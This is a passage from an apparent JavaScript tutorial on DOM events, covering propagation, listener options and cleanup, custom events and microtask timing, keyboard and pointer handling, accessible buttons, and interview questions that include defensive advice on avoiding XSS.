const plain = new Event("save");  <span class="c">// cancelable defaults to false</span>
console.log("returned " + doc.dispatchEvent(plain) + ", defaultPrevented " + plain.defaultPrevented);</code></pre>
</div>
<p class="sub">
  The first dispatch returns <code>false</code>: the veto worked. The
  second returns <code>true</code>: the event was not cancelable.
  Delete the <code>stopImmediatePropagation</code> line and run it
  again.
</p>
<p>
  Use <code>stopPropagation</code> rarely: it hides the event from every
  ancestor, including a delegated listener, a "click outside" listener
  on <code>document</code>, or analytics. To make an ancestor ignore a
  click a child handled, have the child call
  <code>preventDefault()</code> and the ancestor check
  <code>defaultPrevented</code>, as long as cancelling the click's own
  default action (following a link, ticking a box) is acceptable. And <code>return false</code> from an
  <code>addEventListener</code> listener does nothing; only an
  <code>onclick</code> property treats it as "cancel".
</p>

<h3>Listener options and removing listeners</h3>
<p>
  The third argument of <code>addEventListener</code> can be an options
  object:
</p>
<table>
  <tr><th>Option</th><th>Effect</th><th>Typical use</th></tr>
  <tr><td><code>capture: true</code></td><td>run in the capture phase (an older form passes just <code>true</code>)</td><td>an ancestor that must hear first</td></tr>
  <tr><td><code>once: true</code></td><td>removed automatically just before its first run</td><td>a one-shot: first interaction, an animation's end</td></tr>
  <tr><td><code>passive: true</code></td><td>promises not to call <code>preventDefault</code>; if it does, the call is ignored</td><td><code>touchstart</code>, <code>touchmove</code>, <code>wheel</code></td></tr>
  <tr><td><code>signal</code></td><td>removed when that <code>AbortSignal</code> aborts</td><td>cleaning up everything a component added</td></tr>
</table>
<p>
  <b>Why passive exists.</b> A <code>wheel</code> or
  <code>touchmove</code> listener could call
  <code>preventDefault()</code> to stop scrolling, so before scrolling
  the browser must run it on the main thread and wait. If that thread is
  busy, scrolling stutters. A passive listener promises not to cancel,
  so scrolling starts at once. The
  DOM standard makes <code>touchstart</code>, <code>touchmove</code>,
  <code>wheel</code> and <code>mousewheel</code> listeners on
  <code>window</code>, <code>document</code>, the root element and
  <code>body</code> passive by default; anywhere else, ask for it.
</p>
<p>
  <b>Removing a listener</b> needs the same three things it was added
  with: the type, the very same function object, and the same capture
  flag. <code>once</code> and <code>passive</code> do not take part in
  the match.
</p>
<pre><code>function onKey(e) { ... }
window.addEventListener("keydown", onKey, { capture: true });
window.removeEventListener("keydown", onKey);                    <span class="c">// no match: capture differs</span>
window.removeEventListener("keydown", onKey, { capture: true }); <span class="c">// removed</span>

el.addEventListener("click", () =&gt; go());
el.removeEventListener("click", () =&gt; go());   <span class="c">// removes nothing: a different function object</span></code></pre>
<p>
  Identity is compared, not source text, so keep a reference to any
  listener you will remove. The same rule means adding one function
  twice with the same type and capture flag registers it once. The
  tidiest cleanup is an <code>AbortController</code>: pass its signal to
  every listener a component adds, and one call removes them all:
</p>
<pre><code>function mountMenu(menu) {
  const ac = new AbortController();
  const opts = { signal: ac.signal };
  menu.addEventListener("click", onPick, opts);
  document.addEventListener("keydown", onEscape, opts);
  window.addEventListener("resize", onResize, opts);
  return () =&gt; ac.abort();       <span class="c">// the unmount function</span>
}</code></pre>
<p>
  Listeners on a removed node are collected with the node. The ones
  that leak sit on long-lived targets like <code>window</code>, added by
  a component that is gone; their closures keep its data alive, as
  <a href="/notes/closures">Closures</a> described, and they keep
  running.
</p>
<div class="predict" data-answer="c">
  <p class="predict__ask">Predict the output</p>
  <pre><code>const t = new EventTarget();
const log = [];
function a() { log.push("a"); }

t.addEventListener("ping", a);
t.addEventListener("ping", a);                              <span class="c">// same function, same capture flag</span>
t.addEventListener("ping", () =&gt; log.push("b"), { once: true });

log.push("before");
t.dispatchEvent(new Event("ping"));
log.push("after");
t.dispatchEvent(new Event("ping"));
console.log(log.join(" "));</code></pre>
  <ul class="predict__choices">
    <li data-choice="a"><code>before a a b after a a</code></li>
    <li data-choice="b"><code>before after a b a</code></li>
    <li data-choice="c"><code>before a b after a</code></li>
    <li data-choice="d"><code>before a b after a b</code></li>
  </ul>
  <div class="predict__why">
    <p>
      The second <code>addEventListener("ping", a)</code> is a duplicate
      and is ignored. <code>dispatchEvent</code> is synchronous: every
      listener runs before it returns, so <code>a</code> and
      <code>b</code> come before <code>"after"</code>. The
      <code>once</code> listener is removed as it runs, so the second
      dispatch reaches only <code>a</code>.
    </p>
  </div>
</div>

<h3>Custom events</h3>
<p>
  Your code can dispatch its own events, which turns the DOM into a
  message bus: a cart announces "cart changed" without knowing who
  listens.
</p>
<pre><code>cart.dispatchEvent(new CustomEvent("cart:change", {
  detail: { count: 3 },   <span class="c">// your payload</span>
  bubbles: true,          <span class="c">// default false</span>
}));

document.addEventListener("cart:change", (e) =&gt; {
  badge.textContent = String(e.detail.count);
});</code></pre>
<p>
  Three defaults trip people up. <code>bubbles</code> is
  <code>false</code>, so without it the listener on
  <code>document</code> above hears nothing. <code>cancelable</code> is
  <code>false</code>, so <code>preventDefault</code> has no effect
  unless you set it. And the listener must be registered before you
  dispatch: there is no replay. A fourth flag,
  <code>composed</code> (default <code>false</code>), matters only with
  shadow DOM: it lets the event leave a component's shadow root. Dispatched events have
  <code>isTrusted</code> <code>false</code> and cannot stand in for a
  real user gesture, for example to open a popup.
</p>
<p>
  Dispatch is synchronous, which matters for promises. For a real
  click, the browser drains the microtask queue from
  <a href="/notes/single-thread">One thread</a> between listeners. When
  your code calls <code>dispatchEvent</code> or <code>el.click()</code>,
  your code is still on the stack, so microtasks wait until it
  finishes.
</p>
<div class="predict" data-answer="d">
  <p class="predict__ask">Predict the output</p>
  <pre><code>const t = new EventTarget();
t.addEventListener("go", () =&gt; {
  Promise.resolve().then(() =&gt; console.log("micro 1"));
  console.log("listener 1");
});
t.addEventListener("go", () =&gt; {
  Promise.resolve().then(() =&gt; console.log("micro 2"));
  console.log("listener 2");
});
t.dispatchEvent(new Event("go"));
console.log("after dispatch");</code></pre>
  <ul class="predict__choices">
    <li data-choice="a"><code>listener 1, micro 1, listener 2, micro 2, after dispatch</code></li>
    <li data-choice="b"><code>after dispatch, listener 1, listener 2, micro 1, micro 2</code></li>
    <li data-choice="c"><code>listener 1, listener 2, micro 1, micro 2, after dispatch</code></li>
    <li data-choice="d"><code>listener 1, listener 2, after dispatch, micro 1, micro 2</code></li>
  </ul>
  <div class="predict__why">
    <p>
      Microtasks run only when the call stack is empty. During
      <code>dispatchEvent</code> the calling script is still on the
      stack, so both promise callbacks wait until after the last
      <code>console.log</code>. A real user click on an element with
      these two listeners would print choice a's first four lines,
      because the browser empties the stack between listeners. Tests
      that simulate clicks with <code>el.click()</code> can therefore
      see a different order from real users.
    </p>
  </div>
</div>

<h3>Keyboard, pointer and accessibility</h3>
<h4>Keys: key versus code</h4>
<pre><code>input.addEventListener("keydown", (e) =&gt; {
  e.key;        <span class="c">// what the key means: "a", "A", "Enter", "Escape", "ArrowUp"</span>
  e.code;       <span class="c">// which physical key: "KeyA" for both a and A</span>
  e.repeat;     <span class="c">// true while the key is held down and auto-repeating</span>
  if (e.key === "Enter" &amp;&amp; !e.shiftKey &amp;&amp; !e.isComposing) send();
});</code></pre>
<p>
  Use <code>key</code> for meaning (Enter, Escape, shortcuts), since it
  accounts for Shift and layout, and <code>code</code> for position,
  such as WASD in a game. The <code>isComposing</code> check protects
  users typing Chinese, Japanese or Korean, who press Enter to confirm a
  word. <code>keypress</code> is deprecated; use
  <code>keydown</code>.
</p>

<h4>Pointer events</h4>
<p>
  Pointer events cover mouse, touch and pen:
  <code>pointerdown</code>, <code>pointermove</code>,
  <code>pointerup</code> and <code>pointercancel</code>, with
  <code>e.pointerType</code> saying which. For a mouse press
  the order is <code>pointerdown</code>, <code>mousedown</code>,
  <code>pointerup</code>, <code>mouseup</code>, then
  <code>click</code>. For a drag, call
  <code>el.setPointerCapture(e.pointerId)</code> in
  <code>pointerdown</code>, so moves keep arriving at your element even
  when the pointer leaves it. But for "the user activated this", listen
  for <code>click</code>, not <code>pointerdown</code>: a click also
  fires when a keyboard user activates a button.
</p>

<h4>A click handler on a div is not a button</h4>
<p>
  <code>&lt;div onclick="save()"&gt;Save&lt;/div&gt;</code> works with a
  mouse and fails nearly everyone else:
</p>
<table>
  <tr><th>Behaviour</th><th><code>&lt;button type="button"&gt;</code></th><th><code>&lt;div&gt;</code> with a click listener</th></tr>
  <tr><td>Reachable with Tab</td><td>yes</td><td>no, until you add <code>tabindex="0"</code></td></tr>
  <tr><td>Enter and Space fire <code>click</code></td><td>yes</td><td>no, until you handle <code>keydown</code> and <code>keyup</code> yourself</td></tr>
  <tr><td>Announced as "button" by screen readers</td><td>yes</td><td>no, until you add <code>role="button"</code></td></tr>
  <tr><td>Can be disabled</td><td><code>disabled</code> blocks clicks and focus</td><td>you track it, plus <code>aria-disabled</code></td></tr>
  <tr><td>Visible focus ring</td><td>from the browser</td><td>only if your CSS draws one</td></tr>
</table>
<p>
  Rebuilding all of that is possible (the ARIA Authoring Practices
  describe how; note <code>tabindex="0"</code>, never a positive number,
  which reorders the whole page's tab sequence), but each part is a
  chance to get it wrong. Use
  <code>&lt;button type="button"&gt;</code> and style it. The
  <code>type</code> matters: a button inside a form defaults to
  <code>type="submit"</code>, so an untyped "Cancel" button submits the
  form. Native buttons fire <code>click</code> when Enter goes down and
  when Space comes back up, so one click listener serves mouse, touch
  and keyboard. Likewise, navigation belongs in
  <code>&lt;a href&gt;</code>, so "open in new tab" keeps working.
</p>
<p>
  For forms, listen for <code>submit</code> on the form, not
  <code>click</code> on its button: Enter in a text field submits too,
  as the playground showed. <code>input</code> fires as the user types;
  <code>change</code> fires when the change is committed (on blur for a
  text field, at once for a checkbox). <code>value</code> is a string,
  even for <code>type="number"</code>; <code>valueAsNumber</code> gives
  the number (<code>NaN</code> when the field is empty).
</p>

<h3>Batching DOM writes</h3>
<p>
  Appending 200 rows without reading anything in between costs one
  layout, not 200; what costs many is reading geometry between writes,
  the forced layout covered in
  <a href="/notes/in-the-browser">Inside the browser</a>, whose fix
  (all reads, then all writes) applies unchanged. Inserting built rows
  in one call is still good practice: each insertion into the live
  document notifies mutation observers and anything else watching the
  tree, and one call turns 200 of those into one:
</p>
<pre><code>const rows = items.map((item) =&gt; {
  const li = document.createElement("li");
  li.textContent = item.title;          <span class="c">// safe: text, not HTML</span>
  li.dataset.id = item.id;
  return li;
});
list.replaceChildren(...rows);           <span class="c">// one call swaps the old rows for the new</span></code></pre>
<p>
  Older code uses a <code>DocumentFragment</code>, an invisible
  container whose children move into the page when it is appended; it
  is still the answer for arrays too large to spread into one call. For
  writes driven by frequent events, such as following the pointer,
  schedule them with <code>requestAnimationFrame</code> to get one
  write per frame.
</p>

<h3>The traps, collected</h3>
<ul>
  <li><b><code>innerHTML</code> with user text</b>: XSS through attributes like <code>onerror</code>, even though inserted <code>&lt;script&gt;</code> tags do not run.</li>
  <li><b><code>event.target</code> for the element you attached to</b>: it may be a child icon.</li>
  <li><b><code>closest</code> without <code>contains</code></b>: a match outside your container.</li>
  <li><b>Removing with a new arrow</b> or the wrong capture flag: nothing is removed.</li>
  <li><b><code>stopPropagation</code></b>: breaks delegation and "click outside".</li>
  <li><b>A custom event without <code>bubbles: true</code></b>, heard on an ancestor.</li>
  <li><b>A live collection changed while looping</b>: elements are skipped.</li>
  <li><b><code>getAttribute("value")</code></b>: the starting value, not what was typed.</li>
  <li><b>A clickable <code>div</code></b>, or an untyped button inside a form.</li>
  <li><b>Reading layout between DOM writes</b> in a loop (see <a href="/notes/in-the-browser">Inside the browser</a>).</li>
</ul>

<h3>Interview questions</h3>

<h4>1. What happens, in order, when a user clicks a button inside a list?</h4>
<p>
  <b>Model answer.</b> "The browser builds the event's path from the
  target up to <code>window</code>. It runs capture listeners from the
  top down to the target's parent, then the target's own listeners,
  capture ones first, then ordinary listeners from the parent back up to
  <code>window</code>. Every listener gets the same event object:
  <code>target</code> stays the clicked element and
  <code>currentTarget</code> is whichever element's listener is running.
  Then, unless someone called <code>preventDefault</code>, the default
  action happens."
</p>
<p>
  <b>Follow-up: which events do not bubble, and how do you handle them
  on a parent?</b> "<code>focus</code>, <code>blur</code>,
  <code>mouseenter</code>, <code>mouseleave</code>, and
  <code>load</code> or <code>error</code> on images, among others. I use
  a bubbling twin like <code>focusin</code>, or listen on the ancestor
  with <code>capture: true</code>: non-bubbling events still have a
  capture phase."
</p>
<div class="warn">
  <span class="ttl">&#9888; The trap</span>
  Many candidates say <code>stopPropagation()</code> stops the form
  submitting or the link navigating. It does not: propagation and the
  default action are separate. <code>preventDefault()</code> cancels
  the action and leaves the event travelling;
  <code>stopPropagation()</code> does the reverse.
</div>

<h4>2. What is event delegation, and when does it go wrong?</h4>
<p>
  <b>Model answer.</b> "One listener on a container instead of one per
  child. Clicks on any row bubble to the container, where
  <code>event.target.closest(selector)</code> finds the row, a
  <code>contains</code> check confirms it is mine, and I read its data
  attributes. Rows added later work without new listeners."
</p>
<p>
  <b>Follow-up: what breaks it?</b> "An event that does not bubble, so
  I use <code>focusin</code> rather than <code>focus</code>. A child
  calling <code>stopPropagation</code>, so the event never arrives.
  Nested markup, where <code>closest</code> climbs past the container,
  which the <code>contains</code> check catches. And for very frequent
  events like <code>pointermove</code> the lookup runs on every one, so
  I measure before delegating those."
</p>

<h4>3. Why is innerHTML dangerous, and what do you use instead?</h4>
<p>
  <b>Model answer.</b> "It parses its input as HTML, so user text can
  become elements with handler attributes, like an
  <code>&lt;img&gt;</code> with <code>onerror</code>, which run as my
  page. That is XSS. For text I use <code>textContent</code>; for
  structure, <code>createElement</code> plus <code>textContent</code>;
  for an unavoidable HTML string, I escape every value, ampersand
  first."
</p>
<p>
  <b>Follow-up: users need to post formatted comments. Now what?</b>
  "Then I sanitise with an allow-list, keeping tags like
  <code>b</code> and <code>a</code> and dropping handler attributes and
  <code>javascript:</code> URLs, using a maintained library such as
  DOMPurify, not my own regex. A Content Security Policy that blocks
  inline script is the second layer."
</p>

<h4>4. How do you make sure a component's listeners are cleaned up?</h4>
<p>
  <b>Model answer.</b> "Listeners on elements the component owns go away
  with them; the risky ones are on <code>window</code> and
  <code>document</code>. I create one <code>AbortController</code> per
  mount, pass its <code>signal</code> to every
  <code>addEventListener</code>, and call <code>abort()</code> on
  unmount, with no handler references to keep."
</p>
<p>
  <b>Follow-up: why does removeEventListener sometimes do nothing?</b>
  "It matches on type, the exact function object and the capture flag.
  A new arrow with the same body is a different function, and a missing
  <code>capture: true</code> is a different registration. Nothing
  matches, the call silently does nothing, and the listener keeps
  running."
</p>

<p><b>How to recognise a DOM-and-events question in the wild:</b></p>
<ul>
  <li>Rows with buttons, plus "add a row": delegation.</li>
  <li>Works on the button text, not its icon: <code>target</code> versus <code>currentTarget</code>.</li>
  <li>"Close the dropdown on an outside click": a <code>document</code> listener and <code>contains</code>.</li>
  <li>User names or comments shown on the page: XSS.</li>
  <li>"It fires twice" after switching views: listeners never removed.</li>
</ul>

<div class="say">
  <span class="ttl">Say it like this &rarr;</span> "An event walks a fixed
  path: capture down, the target, bubble up. <code>target</code> is where
  it started, <code>currentTarget</code> is who is listening now.
  Delegation uses bubbling plus <code>closest</code>.
  <code>preventDefault</code> cancels the browser's action,
  <code>stopPropagation</code> cancels the travel, and user text goes in
  through <code>textContent</code>, not <code>innerHTML</code>."
</div>

<div class="bx is-ref">
  <span class="ttl">Before you move on</span>
  <ul>
    <li>Say which selector methods return live lists, and what each gives when nothing matches.</li>
    <li>Explain why <code>innerHTML</code> with user text is XSS even though inserted scripts do not run, and name two safe alternatives.</li>
    <li>Give two cases where an attribute and its property disagree.</li>
    <li>List the listeners for a nested click in run order, with <code>target</code> and <code>currentTarget</code> at each.</li>
    <li>Write a delegated listener with <code>closest</code> and <code>contains</code>, and justify each line.</li>
    <li>Say what <code>preventDefault</code>, <code>stopPropagation</code> and <code>stopImmediatePropagation</code> each stop.</li>
    <li>Explain <code>passive</code>, <code>once</code> and <code>signal</code>, and why removing with a fresh arrow fails.</li>
    <li>Make a custom event an ancestor can hear, and say why its microtasks run later.</li>
    <li>List what a native <code>&lt;button&gt;</code> gives that a clickable <code>div</code> does not.</li>
  </ul>
</div>`,
};
